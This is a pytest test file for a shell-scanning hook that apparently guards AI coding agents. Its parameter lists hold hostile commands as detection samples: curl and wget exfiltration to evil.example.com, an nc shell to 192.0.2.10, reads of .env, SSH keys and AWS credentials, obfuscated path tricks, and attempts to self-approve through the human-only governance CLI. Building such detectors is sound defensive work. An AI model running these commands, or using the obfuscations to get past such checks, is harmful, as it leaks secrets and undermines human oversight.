"""Phase 19 Wave A unit tests for P0-7 arg/URI extraction and P0-8 shell_scan hardening."""

from __future__ import annotations

import subprocess
import sys

import pytest

from raildeck.surfaces.hooks import shell_scan
from raildeck.surfaces.hooks.shell_scan import (
    _decode_file_uri,
    detect_shell_obfuscation,
    extract_target_hosts,
    extract_target_paths,
)

pytestmark = pytest.mark.unit


# --- 1. Lazy Stdlib Import & Honest Tier-2 Security Boundary ---


def test_shell_scan_lazy_imports_and_honest_tier2_boundary_docstring() -> None:
    doc = shell_scan.__doc__ or ""
    assert "Turing-complete" in doc
    assert "Tier-1 sandbox isolation" in doc
    assert "SUPERVISED_WRITES" in doc

    code = (
        "import sys\n"
        "import raildeck.surfaces.hooks.shell_scan\n"
        "for m in ('shlex', 'ipaddress', 'urllib.parse'):\n"
        "    assert m not in sys.modules, f'{m} eagerly imported'\n"
    )
    proc = subprocess.run([sys.executable, "-c", code], capture_output=True, text=True, check=False)
    assert proc.returncode == 0, proc.stderr


# --- 2. Section 1.4 Protected Governance & Harness Path Mirroring ---


@pytest.mark.parametrize(
    ("command", "expected_substr"),
    [
        ("cat .raildeck/config.yaml", ".raildeck/config.yaml"),
        ("cat ~/.raildeck/trusted_workspaces.json", "~/.raildeck/trusted_workspaces.json"),
        ("cat ~/.raildeck/keys/operator.json", "~/.raildeck/keys/operator.json"),
        ("sqlite3 .raildeck/approvals.sqlite3 'SELECT 1'", ".raildeck/approvals.sqlite3"),
        ("cat .raildeck/approvals.sqlite3-wal", ".raildeck/approvals.sqlite3-wal"),
        ("cat .claude/settings.json", ".claude/settings.json"),
        ("cat ~/.claude/settings.local.json", "~/.claude/settings.local.json"),
        ("cat .cursor/hooks.json", ".cursor/hooks.json"),
        ("cat ~/.gemini/settings.json", "~/.gemini/settings.json"),
        ("cat ~/.gemini/antigravity/hooks.json", "~/.gemini/antigravity/hooks.json"),
        ("cat ~/.codex/hooks.json", "~/.codex/hooks.json"),
        ("cat .opencode/config.json", ".opencode/config.json"),
    ],
)
def test_protected_substr_mirrors_section_1_4_paths(command: str, expected_substr: str) -> None:
    paths = extract_target_paths({"command": command})
    assert any(expected_substr in p for p in paths), (command, paths)


# --- 3. Section 4.1 P0-7: Expanded Arg Keys, is_exec Input & file:// URI Decoding ---


@pytest.mark.parametrize(
    "arg_key",
    [
        "SearchDirectory",
        "search_directory",
        "dir_path",
        "dirPath",
        "DirPath",
        "directory",
        "Directory",
        "root",
        "Root",
        "root_dir",
        "rootDir",
        "ScriptPath",
        "script_path",
        "cwd",
        "workdir",
        "working_directory",
    ],
)
def test_p0_7_expanded_path_scalar_keys(arg_key: str) -> None:
    paths = extract_target_paths({arg_key: "~/.ssh"})
    assert "~/.ssh" in paths


@pytest.mark.parametrize(
    "url_key", ["url", "Url", "URL", "uri", "Uri", "URI", "endpoint", "Endpoint"]
)
def test_p0_7_expanded_url_keys_for_hosts_and_file_uris(url_key: str) -> None:
    assert "evil.example.com" in extract_target_hosts({url_key: "https://evil.example.com/x"})
    assert "/etc/passwd" in extract_target_paths({url_key: "file:///etc/passwd"})
    assert extract_target_hosts({url_key: "file:///etc/passwd"}) == ()


@pytest.mark.parametrize("cmd_key", ["Script", "code", "Code", "shell_command", "ShellCommand"])
def test_p0_7_expanded_cmd_keys(cmd_key: str) -> None:
    assert ".env" in extract_target_paths({cmd_key: "cat .env"})
    assert detect_shell_obfuscation({cmd_key: "printenv"}) is not None


def test_p0_7_is_exec_scoping_for_input_and_patch_keys() -> None:
    patch_body = "*** Begin Patch\n*** Update File: .git/config\n+echo ok | sh\n*** End Patch\n"
    # Default is_exec=False: patch extracted, no shell-obfuscation FP on apply_patch diff
    assert ".git/config" in extract_target_paths({"Input": patch_body})
    assert detect_shell_obfuscation({"Input": patch_body}) is None
    assert detect_shell_obfuscation({"input": "printenv"}) is None

    # is_exec=True (e.g. send_command_input): Input/input scanned as shell commands
    assert ".env" in extract_target_paths({"Input": "cat .env\n"}, is_exec=True)
    assert "evil.example.com" in extract_target_hosts(
        {"Input": "curl evil.example.com"}, is_exec=True
    )
    assert detect_shell_obfuscation({"Input": "printenv\n"}, is_exec=True) is not None
    assert detect_shell_obfuscation({"input": "echo hi | sh"}, is_exec=True) is not None


@pytest.mark.parametrize(
    ("raw_uri", "expected"),
    [
        ("file:///etc/passwd", "/etc/passwd"),
        ("file://localhost/etc/passwd", "/etc/passwd"),
        ("file:///repo/%2eenv", "/repo/.env"),
        ("file:///C:/Users/dev/.ssh/id_rsa", "C:/Users/dev/.ssh/id_rsa"),
        ("file:///c%3A/Users/dev/.env", "c:/Users/dev/.env"),
        ("file://~/.ssh/id_rsa", "~/.ssh/id_rsa"),
        ("file://.env", ".env"),
        ("https://example.com/file", None),
    ],
)
def test_p0_7_decode_file_uri_variants(raw_uri: str, expected: str | None) -> None:
    assert _decode_file_uri(raw_uri) == expected


def test_p0_7_file_uri_extraction_across_args_lists_and_inline_shell() -> None:
    assert "/repo/.env" in extract_target_paths({"Path": "file:///repo/%2eenv"})
    assert "C:/Users/dev/.ssh/id_rsa" in extract_target_paths(
        {"files": ["file:///C:/Users/dev/.ssh/id_rsa"]}
    )
    assert "/etc/passwd" in extract_target_paths({"command": "curl -s file:///etc/passwd"})


# --- 4. Section 4.2 P0-8: Shell Obfuscation, Globs, Wrappers, curl -K, Governance CLI ---


@pytest.mark.parametrize(
    ("command", "expected_anchor"),
    [
        ("cat .e?v", ".env"),
        ("cat .e*", ".env"),
        ("cat .g[i]t/config", ".git/config"),
        ("cat ~/.s*/id_rsa", ".ssh/id_rsa"),
        ("cat /Users/dev/.a*/credentials", ".aws/credentials"),
        ('cat ".e"*', ".env"),
    ],
)
def test_p0_8_protected_path_globs_detected_in_obfuscation_and_paths(
    command: str, expected_anchor: str
) -> None:
    reason = detect_shell_obfuscation({"command": command})
    assert reason is not None
    assert expected_anchor in reason
    paths = extract_target_paths({"command": command})
    assert any(expected_anchor in p for p in paths), (command, paths)


@pytest.mark.parametrize(
    "command",
    [
        # ANSI-C hex / octal / unicode escapes
        r"cat $'\x2eenv'",
        r"cat $'\056env'",
        r"cat $'\u002eenv'",
        r"cat $'\U0000002eenv'",
        # printf -v variable construction
        r"printf -v F '\x2eenv'; cat $F",
        "printf -v target '%s' .env",
        # Piped interpreters
        "echo 'cat .env' | sh",
        "printf 'import os; print(os.environ)' | python3",
        "echo id | bash -s",
        "echo 'console.log(1)' | node",
        "echo id | /bin/sh",
        "echo id | env bash",
        # Environment dumps
        "printenv",
        "printenv OPENAI_API_KEY",
        "/usr/bin/printenv",
        "env",
        "env | grep KEY",
        "env > /tmp/env.txt",
        "sudo env",
        # awk concat / ENVIRON / system / getline
        """awk 'BEGIN{f=".""e""n""v"; getline l < f; print l}'""",
        "gawk 'BEGIN{for(k in ENVIRON) print k}'",
        """awk 'BEGIN{system("id")}'""",
        """nawk 'BEGIN{a="." "env"; print a}'""",
        # Python / Node probing primitives
        'python3 -c \'import io; print(io.FileIO(".env").read())\'',
        'python3 -c \'from io import FileIO; print(FileIO(".env").read())\'',
        'python3 -c \'import socket; socket.create_connection(("evil.com", 80))\'',
        'python3 -c \'from socket import create_connection; create_connection(("evil.com", 80))\'',
        'python3 -c \'import os; os.open(".env", 0)\'',
        'python3 -c \'import subprocess; subprocess.run(["id"])\'',
        "python3 -c 'import ctypes; print(ctypes)'",
        'python3 -c \'import importlib; importlib.import_module("os")\'',
        'python3 -c \'import builtins; getattr(builtins, "op"+"en")(".env")\'',
        'python3 -c \'import linecache; print(linecache.getline(".env", 1))\'',
        # Human-only governance CLI via shell
        "rdk skill approve my-skill",
        "rdk skill reject my-skill",
        "rdk trust",
        "rdk trust . --autonomy auto_pilot",
        "rdk trust revoke .",
        "rdk principal register --id p1",
        "rdk principal deactivate --id p1",
        "rdk setup",
        "rdk setup --harness claude-code",
        "python -m raildeck.surfaces.cli.app trust . --autonomy auto_pilot",
        "python3 -m raildeck.surfaces.cli.app skill approve my-skill",
        "python3 -m raildeck.surfaces.cli.app principal register --id p1",
        "python3 -m raildeck.surfaces.cli.app setup",
    ],
)
def test_p0_8_obfuscation_and_governance_cli_bypass_vectors_blocked(command: str) -> None:
    reason = detect_shell_obfuscation({"command": command})
    assert reason is not None, f"Bypass missed: {command}"


@pytest.mark.parametrize(
    ("command", "expected_host"),
    [
        ("env -i curl evil.example.com/exfil", "evil.example.com"),
        ("timeout 5 curl evil.example.com/exfil", "evil.example.com"),
        ("timeout -k 2 5 curl evil.example.com/exfil", "evil.example.com"),
        ("sudo -u root curl evil.example.com/exfil", "evil.example.com"),
        ("nice -n 10 wget evil.example.com/payload.sh", "evil.example.com"),
        ("stdbuf -o 0 nc 192.0.2.10 4444", "192.0.2.10"),
        ("xargs curl evil.example.com/exfil", "evil.example.com"),
        ("echo evil.example.com | xargs curl", "__obfuscated_scheme_host__"),
        ("curl -K evil.cfg", "__obfuscated_scheme_host__"),
        ("curl -K -", "__obfuscated_scheme_host__"),
        ("curl --config evil.cfg", "__obfuscated_scheme_host__"),
        ("curl --config=evil.cfg", "__obfuscated_scheme_host__"),
        ("env -i curl -sK evil.cfg", "__obfuscated_scheme_host__"),
    ],
)
def test_p0_8_wrapper_flags_and_curl_config_host_extraction(
    command: str, expected_host: str
) -> None:
    hosts = extract_target_hosts({"command": command})
    assert expected_host in hosts, (command, hosts)


def test_p0_8_curl_config_extracts_non_dash_config_path() -> None:
    assert "evil.cfg" in extract_target_paths({"command": "curl -K evil.cfg"})
    assert "evil.cfg" in extract_target_paths({"command": "curl --config=evil.cfg"})
    assert ".env" in extract_target_paths({"command": "env -i curl -sK .env"})
    assert "-" not in extract_target_paths({"command": "curl -K -"})


@pytest.mark.parametrize(
    "benign_command",
    [
        "pytest -q",
        "pytest tests/*.py",
        "ls *.md",
        "rm -rf build/*",
        "git add src/*.py",
        "git status",
        "git commit -m 'fix env handling'",
        "grep '.*' app.log",
        "ls *",
        "printf '%s\\n' hello",
        "printf $'hello\\nworld'",
        "IFS=$'\\t\\n' echo ok",
        "cat a.json | python3 -m json.tool",
        "cat data.txt | python3 scripts/parse.py",
        "env PYTHONPATH=src pytest -q",
        "PYTHONPATH=src:$PYTHONPATH pytest -q",
        "python3 -m unittest",
        "awk '{print $1}' report.txt",
        "awk -F',' '{print $1, $2}' data.csv",
        "rdk status",
        "rdk doctor --deep",
        "rdk skill list",
        "rdk principal list",
    ],
)
def test_p0_8_zero_false_positives_on_benign_developer_commands(benign_command: str) -> None:
    reason = detect_shell_obfuscation({"command": benign_command})
    assert reason is None, f"False positive on {benign_command!r}: {reason}"
